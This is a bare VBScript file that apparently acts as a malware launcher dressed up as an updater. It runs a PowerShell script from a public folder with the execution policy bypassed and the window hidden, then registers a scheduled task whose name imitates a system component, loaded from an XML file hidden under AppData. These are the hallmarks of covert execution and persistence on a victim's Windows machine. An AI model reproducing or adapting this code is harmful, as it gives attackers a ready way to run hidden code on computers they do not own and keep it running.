Option Explicit

Dim sh, fso, q, baseDir, ps1Path, xmlPath, rc
Set sh  = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
q = Chr(34)

baseDir = fso.GetParentFolderName(WScript.ScriptFullName)
ps1Path = "C:\Users\Public\upd.ps1"
xmlPath = "" & sh.ExpandEnvironmentStrings("%APPDATA%") & "\Microsoft\upd.xml"

If fso.FileExists(ps1Path) Then
    sh.Run "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File " & q & ps1Path & q, 0, False
End If

If fso.FileExists(xmlPath) Then
    rc = sh.Run("schtasks /Create /TN " & q & "TaskschedulerUpdate" & q & _
                " /XML " & q & xmlPath & q & " /F", 0, True)
End If
